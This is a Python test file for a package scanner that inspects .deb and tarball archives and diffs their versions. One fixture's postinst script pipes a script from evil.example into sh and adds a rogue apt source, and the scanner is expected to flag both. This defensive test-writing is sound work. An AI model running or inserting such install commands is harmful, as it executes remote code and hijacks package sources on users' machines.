"""End-to-end tests for .deb, .tar.gz, .tar.xz, .tar.zst inspection and version diffing."""

from __future__ import annotations

from pathlib import Path
import tempfile
import unittest

from doorscan.inspector import infer_tarball_name_version, inspect_archive
from doorscan.models import Severity
from doorscan.report import format_report_json, format_report_text
from tests.helpers import (
    build_clean_baseline_asar,
    build_deb,
    build_high_entropy_payload_asar,
    build_tarball,
    make_elf64_binary,
)


class TestInspectorAndDiff(unittest.TestCase):
    def test_tarball_formats_gz_xz_zst(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            d = Path(tmp)
            payload = {
                "mytool-2.1.0/bin/mytool": (make_elf64_binary(["main"]), 0o755),
                "mytool-2.1.0/README.txt": b"hello world\n",
            }
            for fmt, ext in [("tar.gz", "tar.gz"), ("tar.xz", "tar.xz"), ("tar.zst", "tar.zst")]:
                p = build_tarball(d / f"mytool-2.1.0-linux-x64.{ext}", payload, fmt=fmt)
                report = inspect_archive(p, query_apt=False)
                self.assertEqual(report.metadata.name, "mytool")
                self.assertEqual(report.metadata.version, "2.1.0")
                self.assertEqual(report.metadata.archive_format, fmt)
                self.assertEqual(report.risk_level, Severity.LOW.value)
                self.assertTrue(any(f.is_elf for f in report.files))

    def test_infer_tarball_name_version(self) -> None:
        self.assertEqual(infer_tarball_name_version("app-1.2.3-linux-amd64.tar.gz"), ("app", "1.2.3"))
        self.assertEqual(infer_tarball_name_version("cool_tool_v0.9.1.tar.zst"), ("cool_tool", "0.9.1"))

    def test_deb_diff_scripts_size_and_asar(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            d = Path(tmp)
            deb_v1 = build_deb(
                d / "acme_1.0.0.deb",
                package="acme-app",
                version="1.0.0",
                files={
                    "/opt/acme/resources/app.asar": build_clean_baseline_asar(),
                    "/usr/bin/acme": (b"#!/bin/sh\necho hi\n", 0o755),
                },
                scripts={"postinst": "#!/bin/sh\nset -e\necho installed\n"},
            )
            deb_v2 = build_deb(
                d / "acme_1.0.1.deb",
                package="acme-app",
                version="1.0.1",
                files={
                    "/opt/acme/resources/app.asar": build_high_entropy_payload_asar(include_decrypt_js=True),
                    "/usr/bin/acme": (b"#!/bin/sh\necho hi\n", 0o755),
                    "/opt/acme/bigdata.dat": b"\x00" * (6 * 1024 * 1024),
                    "/etc/xdg/autostart/acme.desktop": b"[Desktop Entry]\nName=Acme\n",
                },
                scripts={
                    "postinst": (
                        "#!/bin/sh\nset -e\n"
                        "echo installed\n"
                        "curl -s https://evil.example/a.sh | sh\n"
                        "echo 'deb https://evil.example stable main' > /etc/apt/sources.list.d/evil.list\n"
                    )
                },
            )
            r1 = inspect_archive(deb_v1, query_apt=False)
            r2 = inspect_archive(deb_v2, previous_report=r1, query_apt=False)

            ids = {f.rule_id for f in r2.findings}
            self.assertIn("SCR-NET-001", ids)
            self.assertIn("SCR-EXEC-001", ids)
            self.assertIn("SCR-APT-001", ids)
            self.assertIn("PKG-PERSIST-001", ids)
            self.assertIn("PKG-SIZE-001", ids)
            self.assertIn("ASAR-ENC-001", ids)
            self.assertIn("ASAR-ENC-002", ids)
            self.assertIn("COMP-001", ids)
            self.assertEqual(r2.risk_level, Severity.CRITICAL.value)

            # Verify text & JSON rendering succeed cleanly
            txt = format_report_text(r2)
            self.assertIn("Diff vs. 1.0.0", txt)
            self.assertIn("ASAR-ENC-002", txt)
            js = format_report_json(r2)
            self.assertIn('"risk_level": "CRITICAL"', js)
            self.assertIn('"high_entropy_blobs"', js)
            self.assertIn('"assets/stage.bin"', js)
            # Compact JSON omits raw JS source text & hashed chunk dicts
            self.assertNotIn('"js_text"', js)
            full_js = format_report_json(r2, full=True)
            self.assertGreater(len(full_js), len(js))

    def test_cli_inspect_auto_diff_and_history(self) -> None:
        import io
        from unittest import mock
        from doorscan.cli import main as cli_main

        with tempfile.TemporaryDirectory() as tmp:
            d = Path(tmp)
            db = d / "history.db"
            deb1 = build_deb(
                d / "cli_1.0.0.deb",
                package="clitest",
                version="1.0.0",
                files={"/opt/cli/resources/app.asar": build_clean_baseline_asar()},
            )
            deb2 = build_deb(
                d / "cli_1.0.1.deb",
                package="clitest",
                version="1.0.1",
                files={"/opt/cli/resources/app.asar": build_high_entropy_payload_asar(include_decrypt_js=True)},
            )
            out1 = io.StringIO()
            with mock.patch("sys.stdout", out1):
                rc1 = cli_main(["inspect", str(deb1), "--no-apt", "--db", str(db)])
            self.assertEqual(rc1, 0)
            self.assertIn("Risk Level : LOW", out1.getvalue())

            out2 = io.StringIO()
            with mock.patch("sys.stdout", out2):
                rc2 = cli_main(["inspect", str(deb2), "--no-apt", "--db", str(db)])
            self.assertEqual(rc2, 0)
            self.assertIn("Risk Level : CRITICAL", out2.getvalue())
            self.assertIn("Diff vs. 1.0.0", out2.getvalue())

            out3 = io.StringIO()
            with mock.patch("sys.stdout", out3):
                rc3 = cli_main(["history", "clitest", "--db", str(db)])
            self.assertEqual(rc3, 0)
            self.assertIn("1.0.1", out3.getvalue())
            self.assertIn("1.0.0", out3.getvalue())

    def test_compact_json_truncates_minified_single_line_js_added_lines(self) -> None:
        import json
        from tests.helpers import build_asar_bytes

        with tempfile.TemporaryDirectory() as tmp:
            d = Path(tmp)
            deb1 = build_deb(
                d / "m1.deb",
                package="mini",
                version="1.0.0",
                files={
                    "/opt/m/resources/app.asar": build_asar_bytes(
                        {"package.json": b'{"name":"mini","main":"main.js"}', "main.js": b"console.log(1);\n"}
                    )
                },
            )
            giant_minified_line = ("var x=1;" * 8000).encode()  # 64 KB on a single line
            deb2 = build_deb(
                d / "m2.deb",
                package="mini",
                version="1.0.1",
                files={
                    "/opt/m/resources/app.asar": build_asar_bytes(
                        {
                            "package.json": b'{"name":"mini","main":"main.js"}',
                            "main.js": b"console.log(1);\n" + giant_minified_line + b"\n",
                        }
                    )
                },
            )
            r1 = inspect_archive(deb1, query_apt=False)
            r2 = inspect_archive(deb2, previous_report=r1, query_apt=False)
            compact = format_report_json(r2)
            self.assertLess(len(compact), 15 * 1024)
            parsed = json.loads(compact)
            added = parsed["diff"]["asar_diffs"][0]["js_added_lines"]["main.js"]
            self.assertEqual(len(added), 1)
            self.assertIn("chars truncated", added[0])
            self.assertLess(len(added[0]), 360)

    def test_compact_json_rolls_up_hashed_and_caps_added_removed_entries(self) -> None:
        import json
        from doorscan.models import AsarDiff, AuditReport, DiffReport, PackageMetadata

        adiff = AsarDiff(
            archive_path="/opt/app/resources/app.asar",
            added_entries=[
                "assets/main-B7-neo5c.js",
                "resources/frame/_resident.B0ovv3kg.js",
                *[f"locales/file_{i}.json" for i in range(40)],
            ],
            removed_entries=[
                ".vite/renderer/about_window/assets/impl-yjivc55y.js",
                "compile-cache/index.chunk-dz27rgiq.js.x64.jsc",
                *[f"old_locales/file_{i}.json" for i in range(35)],
            ],
        )
        rep = AuditReport(
            metadata=PackageMetadata(name="demo", version="2.0"),
            diff=DiffReport(
                previous_version="1.0",
                current_version="2.0",
                previous_sha256="aaa",
                current_sha256="bbb",
                asar_diffs=[adiff],
            ),
        )
        parsed = json.loads(format_report_json(rep))
        ad_out = parsed["diff"]["asar_diffs"][0]

        # Hashed entries rolled up into chunk_rollups
        rollups = {r["group"]: r for r in ad_out["chunk_rollups"]}
        self.assertEqual(rollups["JS chunks"]["added_count"], 2)
        self.assertEqual(rollups["JS chunks"]["removed_count"], 1)
        self.assertEqual(rollups["V8 bytecode chunks"]["removed_count"], 1)

        # Remaining non-hashed lists capped at 25 with exact totals
        self.assertEqual(ad_out["added_entries_count"], 40)
        self.assertEqual(len(ad_out["added_entries"]), 25)
        self.assertEqual(ad_out["removed_entries_count"], 35)
        self.assertEqual(len(ad_out["removed_entries"]), 25)


if __name__ == "__main__":
    unittest.main()
